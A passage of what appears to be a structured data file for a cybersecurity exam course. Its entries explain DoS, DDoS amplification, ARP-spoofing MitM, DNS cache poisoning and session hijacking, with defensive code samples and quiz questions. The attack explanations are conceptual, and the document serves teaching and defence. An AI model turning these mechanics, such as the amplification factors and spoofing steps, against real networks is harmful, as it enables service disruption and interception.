        definition:
          "A Denial of Service (DoS) attack is an attack originating from a single source (or small set) designed to exhaust a target's bandwidth, CPU, memory, connection tables, or disk space, rendering legitimate service unavailable.",
        whyItExists:
          "Protocols and servers often reserve expensive resources (half-open TCP state, regex backtracking, unindexed SQL joins) per cheap client packet—an asymmetry a single attacker can abuse.",
        howItWorks:
          "1. **TCP SYN Flood (Protocol Exhaustion)**: Attacker sends millions of `SYN` packets with spoofed source IPs; server allocates TCB memory and waits for `ACK` that never comes, filling the half-open `SYN backlog`.\n2. **Application-Layer DoS (Slowloris / ReDoS)**: Sends partial HTTP headers slowly (`Slowloris`) holding worker threads open, or submits catastrophic backtracking regex strings (`ReDoS`) pinning CPU at 100%.\n3. **Mitigations**: **SYN Cookies** (stateless handshake until `ACK` arrives), request timeouts, rate limiting, and non-backtracking regexes.",
        keyDetails: [
          "DoS = **single attacking source** (unlike DDoS = distributed botnet); directly attacks **Availability**.",
          "**SYN Cookies** encode sequence state cryptographically inside the `ISN` of `SYN-ACK` so the server allocates ZERO memory until the client returns a valid `ACK`.",
          "Asymmetric CPU DoS (zip bombs, Billion Laughs XML, ReDoS, unthrottled Argon2) can knock down a server with just a handful of requests."
        ],
        workedExample: {
          title: "TCP SYN Flood Exhausting Backlog vs SYN Cookies",
          scenario:
            "Attacker sends 50,000 spoofed `TCP SYN` packets/sec to `10.10.1.20:443` whose `somaxconn/SYN backlog` is 4,096 slots.",
          expectedOutcome:
            "Without SYN cookies, the backlog fills in <0.1s and real users get `Connection Timed Out`. Enabling `net.ipv4.tcp_syncookies = 1` skips allocating TCB state on `SYN`—real clients completing the 3-way handshake with a valid `ACK` cookie still connect normally."
        },
        visual: {
          title: "TCP SYN Flood Backlog Exhaustion vs SYN Cookie Defense",
          caption: "Spoofed SYNs fill half-open server memory unless SYN cookies defer allocation until ACK.",
          spec: {
            kind: "sequence",
            actors: ["Attacker (Spoofed IPs)", "Target Server (Port 443)", "Legitimate Client"],
            messages: [
              { step: 1, from: 0, to: 1, label: "10,000x SYN (Src: random spoofed IPs)", tone: "error" },
              { step: 2, from: 1, to: 0, label: "SYN-ACK -> vanishes into unreachable IPs", tone: "warn" },
              { step: 3, from: 1, to: 1, label: "Half-open SYN backlog 100% FULL!", tone: "error" },
              { step: 4, from: 2, to: 1, label: "Real SYN -> DROPPED (unless SYN Cookies ON)", note: "SYN Cookie keeps server stateless!", tone: "success" }
            ]
          },
          components: [
            { label: "Spoofed SYN Burst", desc: "Fills server half-open connection queue without completing the 3-way handshake." },
            { label: "Half-Open Backlog", desc: "Finite OS kernel queue holding `SYN_RCVD` TCB structs waiting for final `ACK`." },
            { label: "SYN Cookies", desc: "Encodes connection hash in `SYN-ACK` sequence number, allocating memory only upon valid `ACK`." }
          ],
          walkthroughSteps: [
            "Attacker floods the server with TCP `SYN` packets bearing spoofed non-existent source IPs.",
            "The server replies `SYN-ACK` to unreachable IPs and holds each half-open entry in memory until timeout, exhausting the backlog.",
            "Enabling SYN Cookies defers memory allocation until the client echoes back a valid `ACK`, allowing legitimate clients through."
          ]
        },
        examples: [
          {
            title: "Enabling SYN Cookies & Backlog Hardening on Linux",
            description: "Kernel sysctl tuning protecting TCP listeners against single-source SYN floods.",
            language: "bash",
            code: "sysctl -w net.ipv4.tcp_syncookies=1\nsysctl -w net.ipv4.tcp_max_syn_backlog=8192",
            output: "net.ipv4.tcp_syncookies = 1  # Stateless SYN-ACK defense active"
          }
        ],
        complexity: {
          notes: "SYN cookies require only a fast O(1) SipHash check on incoming ACK without per-SYN RAM allocation."
        },
        prosCons: {
          advantages: [
            "Single-source DoS is straightforward to mitigate via rate limits, IP blocks, SYN cookies, and request timeouts"
          ],
          disadvantages: [
            "Application-layer asymmetric DoS (ReDoS, zip bombs) can bypass network rate limiters using valid-looking slow traffic"
          ],
          useCases: [
            "Hardening Linux/Nginx edge servers against Slowloris, SYN floods, and ReDoS"
          ]
        },
        examPoints: [
          "DoS violates **Availability** from a single origin; DDoS scales the attack across many compromised hosts (botnets).",
          "**SYN Cookies** defeat TCP SYN floods by keeping the server stateless until the final `ACK` completes the 3-way handshake.",
          "Slowloris holds HTTP connections open by dripping incomplete headers slowly—fixed by strict header read timeouts (`client_header_timeout`) and reverse proxies like Nginx."
        ],
        relatedConceptIds: ["sec-ddos", "sec-cia-triad", "sec-firewalls"],
        quickRevision: [
          {
            id: "qr-dos-1",
            type: "Technical",
            question: "How do TCP SYN Cookies defeat a SYN Flood attack?",
            answer: "The server avoids allocating half-open connection memory on `SYN` and encodes connection metadata inside the `SYN-ACK` initial sequence number, allocating state only when the valid `ACK` returns.",
            explanation: "Because spoofed attackers never receive the `SYN-ACK`, they cannot return the matching `ACK` cookie."
          },
          {
            id: "qr-dos-2",
            type: "Comparison",
            question: "How does a Slowloris attack disable a threaded web server using very little bandwidth?",
            answer: "It opens hundreds of HTTP connections and sends partial headers every few seconds so worker threads never finish or timeout.",
            explanation: "Exhausting the server's max worker pool blocks legitimate users even while network bandwidth stays nearly idle."
          }
        ]
      },
      {
        id: "sec-ddos",
        title: "Distributed Denial of Service (DDoS)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "Network & Infrastructure Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "A Distributed Denial of Service (DDoS) attack coordinates thousands to millions of compromised devices (a **Botnet**) or spoofed reflection amplifiers to overwhelm a target's network pipes, state tables, or L7 application endpoints simultaneously.",
        whyItExists:
          "A single attacker's IP is easily blocked by a firewall rule; distributing traffic across 100,000 residential IoT cameras or amplifying UDP replies 50x overwhelms local firewalls and saturates upstream ISP links.",
        howItWorks:
          "1. **Volumetric Attacks (L3/L4 — Gbps/Tbps)**: Flood the ISP pipe with UDP/ICMP or **DNS/NTP/Memcached Reflection Amplification** (attacker spoofs victim's IP in tiny 60B DNS `ANY` query -> amplifiers blast 3,000B responses at victim: 50x amplification!).\n2. **Protocol Exhaustion**: Distributed SYN/ACK floods saturating load-balancer/firewall connection tables.\n3. **Application-Layer L7 DDoS (RPS)**: Botnets complete full TLS handshakes and spam expensive `/search` queries.\n4. **Mitigations**: **Anycast CDN Scrubbing Centers** (Cloudflare/Akamai absorb Tbps across global PoPs), **BCP 38** (ISP source-IP anti-spoofing), and L7 WAF rate-limiting/JS challenges.",
        keyDetails: [
          "Botnet = compromised IoT/servers controlled by a **Botmaster** via C2 (e.g., Mirai botnet).",
          "**Amplification Factor** = Response Bytes / Request Bytes (e.g., NTP `monlist` ~556x, Memcached ~10,000x, DNSSEC `ANY` ~50x); uses **UDP** because UDP has no 3-way handshake, making IP spoofing trivial!",
          "On-premise firewalls CANNOT stop volumetric DDoS if your 10 Gbps ISP fiber pipe is saturated upstream—you need **Anycast cloud scrubbing / BGP Blackholing**."
        ],
        workedExample: {
          title: "DNS Reflection & Amplification Attack Math",
          scenario:
            "A 10,000-node botnet sends 60-byte DNS `ANY` queries (`SrcIP = Victim 203.0.113.10`) to open resolvers returning 3,000-byte responses.",
          expectedOutcome:
            "Each query yields a $3000 / 60 = 50\\times$ amplification. If the botnet transmits 10 Gbps of spoofed requests, the victim's upstream link is slammed with **500 Gbps** of unsolicited DNS replies—stopped only by upstream Anycast scrubbing + ISP BCP 38 ingress filtering."
        },
        visual: {
          title: "Botnet + UDP Reflection Amplification DDoS Topology",
          caption: "Spoofed tiny UDP queries bounce off open resolvers, multiplying traffic 50x onto the victim.",
          spec: {
            kind: "graph",
            directed: true,
            viewBoxWidth: 540,
            viewBoxHeight: 230,
            nodes: [
              { id: "c2", x: 70, y: 115, label: "Botmaster C2", sub: "Triggers Attack", highlight: "warn" },
              { id: "bot1", x: 190, y: 55, label: "Botnet (10k IoT)", sub: "Spoofs Src=Victim", highlight: "warn" },
              { id: "bot2", x: 190, y: 175, label: "Botnet Nodes", sub: "60B DNS ANY", highlight: "warn" },
              { id: "amp1", x: 330, y: 55, label: "Open DNS Resolvers", sub: "50x Amplifiers", highlight: "accent" },
              { id: "amp2", x: 330, y: 175, label: "NTP / Memcached", sub: "Reflected Replies", highlight: "accent" },
              { id: "vic", x: 470, y: 115, label: "Victim / Anycast", sub: "500 Gbps Flood", highlight: "success" }
            ],
            edges: [
              { from: "c2", to: "bot1", weight: "Cmd", highlight: true },
              { from: "c2", to: "bot2", weight: "Cmd", highlight: true },
              { from: "bot1", to: "amp1", weight: "60B Spoofed" },
              { from: "bot2", to: "amp2", weight: "Tiny UDP" },
              { from: "amp1", to: "vic", weight: "3000B (50x)", highlight: true },
              { from: "amp2", to: "vic", weight: "Amplified", highlight: true }
            ]
          },
          components: [
            { label: "Botmaster & Botnet", desc: "Hijacked IoT/servers emitting small UDP packets with the victim's spoofed source IP." },
            { label: "Reflectors / Amplifiers", desc: "Misconfigured open UDP services sending huge replies to the spoofed victim IP." },
            { label: "Anycast Scrubbing Center", desc: "Absorbs and filters Tbps floods across global edge PoPs before forwarding clean traffic to origin." }
          ],
          walkthroughSteps: [
            "The Botmaster commands thousands of compromised bots to send tiny 60-byte UDP queries with `SrcIP = Victim`.",
            "Open DNS/NTP amplifiers faithfully mail 3,000-byte responses back to the Victim's IP (50x amplification).",
            "Anycast CDN scrubbing centers distribute and drop the attack upstream so the origin server stays reachable."
          ]
        },
        examples: [
          {
            title: "Nginx L7 Rate Limiting Against HTTP Floods",
            description: "Throttling excessive requests per client IP with burst queuing.",
            language: "text",
            code: "limit_req_zone $binary_remote_addr zone=api_limit:10m rate=10r/s;\nserver {\n  location /api/search {\n    limit_req zone=api_limit burst=20 nodelay;\n  }\n}",
            output: "Clients exceeding 10 req/s + burst 20 immediately receive HTTP 429 / 503"
          }
        ],
        comparisonTable: {
          title: "DoS vs DDoS Attack Characteristics",
          headers: ["Feature", "DoS", "DDoS"],
          rows: [
            ["Origin Count", "Single source (1-to-1)", "Botnet / Many sources (Many-to-1)"],
            ["IP Blocking Effectiveness", "Easy (block 1 IP)", "Ineffective locally (thousands of IPs)"],
            ["Peak Scale", "Mbps – few Gbps", "Hundreds of Gbps – multi-Tbps"],
            ["Primary Mitigation", "Host firewall, SYN cookies, rate limits", "Anycast Cloud Scrubbing, CDN, WAF, BCP 38"]
          ]
        },
        complexity: {
          notes: "Anycast spreads volumetric ingress across N global PoPs, scaling defense capacity O(N) horizontally."
        },
        prosCons: {
          advantages: [
            "Cloud Anycast scrubbing + WAF + origin IP hiding (allow Cloudflare IPs only) defeats both volumetric and L7 floods"
          ],
          disadvantages: [
            "If the origin server's real IP leaks (e.g., via old DNS records or outbound email headers), attackers can bypass CDN scrubbing directly!"
          ],
          useCases: [
            "E-commerce launches, fintech APIs, DNS authoritative providers"
          ]
        },
        examPoints: [
          "Reflection/Amplification DDoS relies on **UDP** (no handshake, easy IP spoofing) and small-query/large-reply services (DNS, NTP, Memcached).",
          "**BCP 38 (Ingress Filtering)** stops ISPs from forwarding packets with spoofed source IPs, choking reflection attacks at the root.",
          "An on-prem firewall CANNOT stop a volumetric DDoS larger than the site's ISP uplink—traffic must be scrubbed upstream (Anycast CDN/ISP)."
        ],
        relatedConceptIds: ["sec-dos", "sec-cia-triad", "sec-firewalls"],
        quickRevision: [
          {
            id: "qr-ddos-1",
            type: "Technical",
            question: "Why do Reflection/Amplification DDoS attacks use UDP protocols (DNS, NTP, SSDP) instead of TCP?",
            answer: "UDP is connectionless (no 3-way handshake), allowing bots to easily spoof the victim's source IP and redirect large replies to the victim.",
            explanation: "With TCP, a spoofed source IP fails to complete the handshake (`SYN-ACK` goes to the victim, not the attacker)."
          },
          {
            id: "qr-ddos-2",
            type: "Scenario",
            question: "A company buys an expensive 10 Gbps local firewall, yet a 120 Gbps DDoS still takes their site offline. Why?",
            answer: "The 120 Gbps flood saturates the company's upstream ISP link before packets ever reach the local firewall.",
            explanation: "Volumetric floods must be absorbed upstream by a cloud Anycast scrubbing provider or ISP RTBH."
          }
        ]
      },
      {
        id: "sec-mitm",
        title: "Man-in-the-Middle (MitM) Attack",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "Network & Infrastructure Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "A Man-in-the-Middle (MitM / On-Path) attack positions an adversary secretly between two communicating peers so the attacker can intercept, read, modify, or inject traffic in real time while both victims believe they are talking directly.",
        whyItExists:
          "Local LAN protocols (ARP) and legacy plaintext channels (HTTP, Telnet) lack cryptographic authentication, allowing anyone on shared Wi-Fi or a compromised router to redirect traffic through their own NIC.",
        howItWorks:
          "1. **Interception Position**: **ARP Spoofing** on LAN (attacker sends forged `ARP Reply`: tells victim 'I am the Gateway MAC', tells Gateway 'I am Victim MAC'), Rogue Wi-Fi Evil Twin AP, or BGP/DNS hijack.\n2. **Active Relay / Tampering**: Attacker enables IP forwarding, sniffs plaintext creds, or downgrades HTTP links (**SSL Stripping**) unless blocked by **HSTS**.\n3. **Cryptographic Defenses**: End-to-end **TLS with strict X.509 CA validation**, **HSTS (`Strict-Transport-Security`)**, **Dynamic ARP Inspection (DAI)** on switches, and **VPNs**.",
        keyDetails: [
          "MitM violates **Confidentiality** (passive reading) AND **Integrity** (active payload tampering).",
          "**ARP Spoofing** works on L2 LANs because ARP is completely stateless and unauthenticated—fixed by switch **DAI (Dynamic ARP Inspection)** + DHCP Snooping.",
          "**TLS + HSTS** prevents active MitM even on rogue Wi-Fi: the attacker lacks the server's CA-signed private key, so the browser displays a fatal certificate warning."
        ],
        workedExample: {
          title: "LAN ARP Spoofing MitM & How TLS+HSTS Blocks Decryption",
          scenario:
            "On public Wi-Fi, attacker sends spoofed ARP replies putting themselves inline between Laptop (`192.168.1.50`) and Router (`192.168.1.1`). Laptop navigates to `bank.com`.",
          expectedOutcome:
            "For plaintext HTTP, the attacker intercepts cookies and injects JS. For `https://bank.com` with HSTS preloaded, the browser refuses HTTP fallback and rejects the attacker's forged self-signed certificate—blocking the MitM completely."
        },
        visual: {
          title: "ARP-Spoofing MitM Interception vs TLS Certificate Rejection",
          caption: "Attacker hijacks L2 routing via forged ARP; strong TLS + HSTS catches the forged certificate.",
          spec: {
            kind: "sequence",
            actors: ["Victim Laptop", "Attacker (MitM)", "Gateway / Bank Server"],
            messages: [
              { step: 1, from: 1, to: 0, label: "Forged ARP: '192.168.1.1 is at Attacker_MAC'", tone: "error" },
              { step: 2, from: 1, to: 2, label: "Forged ARP: '192.168.1.50 is at Attacker_MAC'", tone: "error" },
              { step: 3, from: 0, to: 1, label: "All Victim packets now route via Attacker", tone: "warn" },
              { step: 4, from: 1, to: 0, label: "Attacker substitutes fake TLS cert (no PrivKey)", tone: "error" },
              { step: 5, from: 0, to: 0, label: "Browser verifies CA chain -> FAILS & ABORTS!", note: "HSTS stops click-through", tone: "success" }
            ]
          },
          components: [
            { label: "Forged ARP Replies", desc: "Poisons both Victim and Gateway ARP caches so traffic detours through Attacker." },
            { label: "Traffic Relay", desc: "Attacker forwards packets to avoid noticeable outage while sniffing plaintext." },
            { label: "TLS + HSTS", desc: "Binds domain to CA-verified Public Key; invalidates MitM certs automatically." }
          ],
          walkthroughSteps: [
            "Attacker sends gratuitous forged ARP replies poisoning both the victim's and gateway's MAC tables.",
            "All victim packets now traverse the attacker's machine first before reaching the router.",
            "When the victim connects over HTTPS, the attacker cannot forge a valid CA-signed cert for `bank.com`—HSTS forces a hard TLS abort."
          ]
        },
        examples: [
          {
            title: "Strict HSTS Header Preventing SSL-Stripping MitM",
            description: "Instructs browsers to refuse plaintext HTTP connections for 1 year across all subdomains.",
            language: "text",
            code: "Strict-Transport-Security: max-age=31536000; includeSubDomains; preload",
            output: "Even on hostile Evil-Twin Wi-Fi, browser upgrades http:// -> https:// locally and blocks invalid certs"
          }
        ],
        complexity: {
          notes: "ARP poisoning requires sending 1 forged frame every few seconds; DAI switch inspection checks DHCP binding table in O(1)."
        },
        prosCons: {
          advantages: [
            "TLS 1.3 + HSTS + VPNs defeat untrusted-network MitM even when the local router itself is hostile"
          ],
          disadvantages: [
            "Users clicking 'Proceed anyway (unsafe)' on TLS warnings surrender MitM protection immediately"
          ],
          useCases: [
            "Defending coffee-shop/airport Wi-Fi users via HSTS + WireGuard VPN",
            "Switch-level LAN hardening (DHCP Snooping + Dynamic ARP Inspection)"
          ]
        },
        examPoints: [
          "**ARP Spoofing / Poisoning** is an L2 LAN MitM technique stopped by **Dynamic ARP Inspection (DAI)** + **DHCP Snooping**.",
          "**SSL Stripping** downgrades `http://` links to plaintext during MitM; **HSTS** (`Strict-Transport-Security`) prevents it.",
          "Unauthenticated Diffie-Hellman is vulnerable to MitM—always authenticate key shares with CA-signed certificates."
        ],
        relatedConceptIds: ["sec-ssl-tls", "sec-diffie-hellman", "sec-dns-spoofing", "sec-vpn"],
        quickRevision: [
          {
            id: "qr-mitm-1",
            type: "Technical",
            question: "How does HSTS (`Strict-Transport-Security`) stop an SSL-Stripping MitM attack?",
            answer: "It forces the browser to automatically upgrade all requests to HTTPS before leaving the device and forbids users from bypassing invalid certificate warnings.",
            explanation: "Because the attacker never sees an initial plaintext HTTP request, they cannot intercept and downgrade links."
          },
          {
            id: "qr-mitm-2",
            type: "Scenario",
            question: "Which Layer-2 switch security feature prevents ARP-spoofing MitM attacks on a corporate office VLAN?",
            answer: "Dynamic ARP Inspection (DAI) paired with DHCP Snooping.",
            explanation: "DAI drops forged ARP packets whose IP-to-MAC mapping does not match the trusted DHCP Snooping binding database."
          }
        ]
      },
      {
        id: "sec-dns-spoofing",
        title: "DNS Spoofing & Cache Poisoning",
        difficulty: "Intermediate",
        estimatedReadMins: 5,
        subtopic: "Network & Infrastructure Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "DNS Spoofing (Cache Poisoning) is an attack that injects forged DNS resource records (e.g., mapping `bank.com` to an attacker's IP) into a client or recursive resolver's cache, silently redirecting all victims using that resolver to rogue servers.",
        whyItExists:
          "Classic DNS runs over unauthenticated plaintext UDP port 53; if a resolver accepts a forged reply carrying a matching 16-bit Transaction ID, every user behind that ISP/corporate resolver gets routed to a phishing or malware IP until TTL expires.",
        howItWorks:
          "1. **Attack Trigger**: Attacker queries a vulnerable resolver for `sub123.bank.com`, forcing it to query upstream.\n2. **Kaminsky Race Condition**: Before the real authoritative server responds, attacker floods the resolver with spoofed UDP replies matching the 16-bit Transaction ID + source port, injecting a poisoned `NS` or `A` record (`bank.com -> 198.51.100.99`) with a long TTL.\n3. **Defenses**:\n   - **Source Port Randomization** (adds ~16 bits entropy beyond TXID).\n   - **DNSSEC** (signs DNS records cryptographically with zone private keys -> blocks forged `A` records).\n   - **DoH / DoT** (encrypts client-to-resolver DNS against local Wi-Fi eavesdropping/tampering).",
        keyDetails: [
          "**DNSSEC** provides **Authenticity & Integrity** (digital signatures `RRSIG` over DNS records), NOT Confidentiality—DoH/DoT provide Confidentiality.",
          "Source Port Randomization + 16-bit TXID makes blind off-path Kaminsky guessing $2^{32}$ harder, though on-path attackers can still read TXID/port unless DNSSEC/DoH/DoT is used.",
          "Note: Even if DNS is poisoned to `198.51.100.99`, `https://` still catches the rogue server unless the attacker also stole a valid TLS cert for `bank.com`!"
        ],
        workedExample: {
          title: "Poisoned DNS Resolver Redirecting `pay.corp.com`",
          scenario:
            "On-path attacker intercepts a client's plaintext UDP:53 query `A pay.corp.com` (`TXID=0x4f12, SrcPort=54102`).",
          expectedOutcome:
            "Attacker races a forged UDP reply (`TXID=0x4f12, DstPort=54102`) answering `pay.corp.com -> 198.51.100.99` (`TTL=86400`). Without DNSSEC or DoH, the client caches `198.51.100.99` for 24 hours. With **DoT/DoH + DNSSEC**, the local sniffer cannot even read the query or forge the `RRSIG` signature."
        },
        visual: {
          title: "DNS Cache Poisoning Race vs DNSSEC / DoH Defense",
          caption: "Spoofed UDP reply beats the real authoritative server unless authenticated by DNSSEC or encrypted via DoH.",
          spec: {
            kind: "sequence",
            actors: ["Recursive Resolver", "Attacker (Forged UDP:53)", "Authoritative DNS"],
            messages: [
              { step: 1, from: 0, to: 2, label: "Query: A pay.corp.com? (TXID=0x4f12)", tone: "accent" },
              { step: 2, from: 1, to: 0, label: "Spoofed Reply: pay.corp.com = 198.51.100.99 (TTL 24h)", note: "Arrives first!", tone: "error" },
              { step: 3, from: 2, to: 0, label: "Real Reply: 203.0.113.20 (Ignored if cache filled)", tone: "warn" },
              { step: 4, from: 0, to: 0, label: "With DNSSEC: Verify RRSIG -> INVALID -> Rejected!", tone: "success" }
            ]
          },
          components: [
            { label: "Plaintext UDP:53 Query", desc: "Lacks cryptographic authentication; any matching TXID + port reply is accepted." },
            { label: "Poisoned Cache Entry", desc: "Redirects all downstream users for the entire spoofed TTL window." },
            { label: "DNSSEC (RRSIG)", desc: "Cryptographically verifies DNS answers up to the root DNSKEY, rejecting spoofed IPs." }
          ],
          walkthroughSteps: [
            "Resolver sends an unencrypted UDP query (`TXID=0x4f12`) for `pay.corp.com`.",
            "Attacker injects a matching forged UDP reply pointing `pay.corp.com` to `198.51.100.99` before the real reply arrives.",
            "When **DNSSEC** is enabled, the resolver checks the `RRSIG` digital signature on the answer, detects the forgery, and discards the poisoned record."
          ]
        },
        examples: [
          {
            title: "Verifying DNSSEC Validation Chain via `dig`",
            description: "The `+dnssec` flag requests `RRSIG` records and confirms the `ad` (Authenticated Data) flag.",
            language: "bash",
            code: "dig +dnssec cloudflare.com A",
            output: ";; flags: qr rd ra ad; QUERY: 1, ANSWER: 3\ncloudflare.com. 300 IN RRSIG A 13 2 300 ..."
          }
        ],
        comparisonTable: {
          title: "DNS Security Extensions Compared",
          headers: ["Protocol", "Port / Transport", "Encrypts Queries?", "Prevents Spoofed Records?"],
          rows: [
            ["Standard DNS", "UDP/TCP 53", "No (Plaintext)", "No"],
            ["DNSSEC", "UDP/TCP 53 + RRSIG", "No (Plaintext)", "Yes (Signed RRSIG chain)"],
            ["DoT (DNS over TLS)", "TCP 853", "Yes", "Yes (between stub & resolver)"],
            ["DoH (DNS over HTTPS)", "TCP 443", "Yes", "Yes (between browser & resolver)"]
          ]
        },
        complexity: {
          notes: "DNSSEC adds ECDSA signature verification (~0.2 ms) cached across the record TTL."
        },
        prosCons: {
          advantages: [
            "Combining DoH/DoT + DNSSEC secures both the last-mile client hop and upstream authoritative integrity"
          ],
          disadvantages: [
            "Misconfigured DNSSEC key rollovers (`RRSIG` expiry) cause instant domain-wide resolution outages"
          ],
          useCases: [
            "Protecting mail routing (MX), banking domains, and ACME DNS-01 validation"
          ]
        },
        examPoints: [
          "**DNSSEC** uses digital signatures (`RRSIG`) to ensure **Integrity & Authenticity** of DNS answers—it does **NOT encrypt** DNS queries!",
          "**DoT (port 853)** and **DoH (port 443)** encrypt DNS queries for **Confidentiality** between client and resolver.",
          "Kaminsky attack exploits predictable 16-bit Transaction IDs and source ports in unauthenticated DNS."
        ],
        relatedConceptIds: ["sec-mitm", "sec-digital-signatures", "sec-ssl-tls"],
        quickRevision: [
          {
            id: "qr-dns-1",
            type: "Comparison",
            question: "What is the security difference between DNSSEC and DoH (DNS over HTTPS)?",
            answer: "DNSSEC cryptographically signs DNS records for Integrity/Authenticity (still plaintext); DoH encrypts DNS queries over HTTPS for Confidentiality/Privacy.",
            explanation: "They solve complementary threats: DNSSEC stops forged records from compromised upstream paths, while DoH stops local ISPs/Wi-Fi sniffers from spying on or tampering with lookups."
          },
          {
            id: "qr-dns-2",
            type: "Technical",
            question: "Which TCP port is standardized for DNS over TLS (DoT)?",
            answer: "Port 853 (whereas DoH shares HTTPS port 443).",
            explanation: "Standard plaintext DNS uses port 53; DoT uses dedicated port 853."
          }
        ]
      },
      {
        id: "sec-session-hijacking",
        title: "Session Hijacking & Fixation",
        difficulty: "Intermediate",
        estimatedReadMins: 5,
        subtopic: "OWASP Web Injection & Session Attacks",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Session Hijacking is the theft or prediction of a victim's active authenticated session identifier (cookie or bearer token) so an attacker can impersonate the victim without ever knowing their password or MFA.",
        whyItExists:
          "Because HTTP is stateless, web servers rely on bearer session IDs (`SID=...`) to remember logged-in users; whoever holds that valid token string IS that user to the server.",
        howItWorks:
          "1. **Sniffing**: Reading unencrypted cookies over plaintext HTTP (fixed by **`Secure` cookie flag** + HSTS).\n2. **XSS / Info-Stealer Theft**: Reading `document.cookie` via injected script (fixed by **`HttpOnly` flag** + XSS output encoding).\n3. **Session Fixation**: Attacker forces a known `SID=1234` onto the victim before login; if the server fails to regenerate a fresh `SID` upon authentication, the attacker becomes logged in!\n4. **Predictable Tokens**: Weak PRNG tokens (`SID=1001, 1002`) guessed sequentially (fixed by ≥128-bit CSPRNG IDs).",
        keyDetails: [
          "The 3 golden Session Cookie Flags: **`Secure`** (HTTPS only), **`HttpOnly`** (no JS access), **`SameSite=Lax/Strict`** (stops CSRF).",
          "ALWAYS **regenerate the session ID** immediately upon login or privilege elevation to defeat Session Fixation.",
          "Enforce idle + absolute session timeouts and server-side revocation on logout (delete session from Redis/DB, don't merely clear browser cookie)."
        ],
        workedExample: {
          title: "Session Fixation Attack Stopped by Post-Login ID Rotation",
          scenario:
            "Attacker visits `shop.com`, gets pre-auth cookie `SID=FIX999`, and tricks Alice into logging in with `SID=FIX999`.",
          expectedOutcome:
            "If `shop.com` reuses `FIX999` after Alice's password passes, the attacker instantly accesses Alice's account! Rotating `SID` on login (`FIX999 -> CSPRNG 0x8f3c...`) invalidates `FIX999` completely."
        },
        visual: {
          title: "Session Hijacking Vectors & Cookie Hardening Defenses",
          caption: "Every hijacking vector maps directly to a mandatory session-lifecycle control.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "v1", title: "Wire Sniffing", items: ["Plaintext HTTP leak", "Fix: Secure + HSTS"], tone: "warn" },
              { id: "v2", title: "XSS Theft", items: ["document.cookie read", "Fix: HttpOnly + CSP"], tone: "error" },
              { id: "v3", title: "Session Fixation", items: ["Pre-login SID reused", "Fix: Rotate SID on login"], tone: "error" },
              { id: "v4", title: "Brute / Guess", items: ["Sequential SID=104", "Fix: 128b CSPRNG + Expiry"], tone: "accent" }
            ],
            links: [
              { from: "v1", to: "v2", label: "Transport -> DOM" },
              { from: "v2", to: "v3", label: "DOM -> Pre-Auth" },
              { from: "v3", to: "v4", label: "Entropy + Rotation" }
            ]
          },
          components: [
            { label: "Secure + HSTS", desc: "Prevents browsers from ever sending the session cookie over unencrypted HTTP." },
            { label: "HttpOnly + CSP", desc: "Blocks JavaScript `document.cookie` exfiltration even if XSS triggers." },
            { label: "Rotate on Login", desc: "Destroys pre-auth session IDs and issues a fresh ≥128-bit CSPRNG ID upon authentication." }
          ],
          walkthroughSteps: [
            "Encrypt transport (`Secure` + HSTS) so network sniffers never see session cookies.",
            "Block script extraction (`HttpOnly`) and cross-site submission (`SameSite=Lax`) on the cookie.",
            "Generate ≥128-bit CSPRNG IDs and ALWAYS rotate the session ID immediately after successful login."
          ]
        },
        examples: [
          {
            title: "Safe Login Session Regeneration in Python (Flask-Style)",
            description: "Clearing pre-auth session state and setting all three security flags.",
            language: "python",
            code: "def handle_login(user):\n    session.clear()                   # Prevent Session Fixation!\n    new_sid = secrets.token_urlsafe(32)  # 256-bit CSPRNG\n    redis.setex(f\"sess:{new_sid}\", 3600, user.id)\n    resp.set_cookie(\"sid\", new_sid, secure=True, httponly=True, samesite=\"Lax\")",
            output: "Set-Cookie: sid=<256b>; Secure; HttpOnly; SameSite=Lax"
          }
        ],
        complexity: {
          notes: "Server-side Redis session lookup is O(1); rotation requires one delete + one write on login."
        },
        prosCons: {
          advantages: [
            "Stateful server-side sessions (Redis) allow instant logout/revocation on compromise (unlike stateless long-lived JWTs)"
          ],
          disadvantages: [
            "Pure bearer tokens without device binding (mTLS/DBSC) can still be replayed if stolen directly by endpoint malware"
          ],
          useCases: [
            "Web authentication, OAuth2 refresh token rotation, SaaS admin sessions"
          ]
        },
        examPoints: [
          "Always **regenerate the session ID upon login** to defeat **Session Fixation**.",
          "Cookie trio: **`Secure`** = HTTPS only; **`HttpOnly`** = blocked from `document.cookie`; **`SameSite`** = CSRF protection.",
          "Server-side logout MUST invalidate the session in server storage (Redis/DB), not just delete the cookie client-side."
        ],
        relatedConceptIds: ["sec-xss", "sec-csrf", "sec-spyware", "sec-mitm"],
        quickRevision: [
          {
            id: "qr-sess-1",
            type: "Scenario",
            question: "How does Session Fixation work, and what single backend step prevents it?",
            answer: "An attacker sets a known session ID in the victim's browser before login and waits for them to authenticate; rotating/regenerating a brand-new session ID upon login prevents it.",
            explanation: "Because the pre-login ID is discarded on authentication, the attacker's known ID remains unauthenticated."
          },
          {
            id: "qr-sess-2",
            type: "Technical",
            question: "What does the `Secure` attribute on an HTTP cookie instruct the browser to do?",
            answer: "Transmit the cookie exclusively over encrypted HTTPS connections, never over plaintext HTTP.",
            explanation: "This prevents passive LAN/Wi-Fi sniffers from capturing session IDs when a user accidentally visits an `http://` link."
          }
        ]
      }
    ]
  },
  {
    id: "sec-t-operations",
    title: "SecOps, Auditing & Governance",
    moduleId: "sec-mod-ops",
    moduleTitle: "Module 5 · SecOps, Auditing & Governance",
    summary:
      "Operational security lifecycle: Vulnerability Assessment vs. Penetration Testing, Security Auditing, NIST Incident Response phases, Backup & Disaster Recovery (RPO/RTO, 3-2-1), and Governance Standards (ISO 27001, NIST CSF, GDPR, PCI-DSS).",
    concepts: [
      {
        id: "sec-vulnerability-assessment",
        title: "Vulnerability Assessment (VA)",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Security Testing & Auditing",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
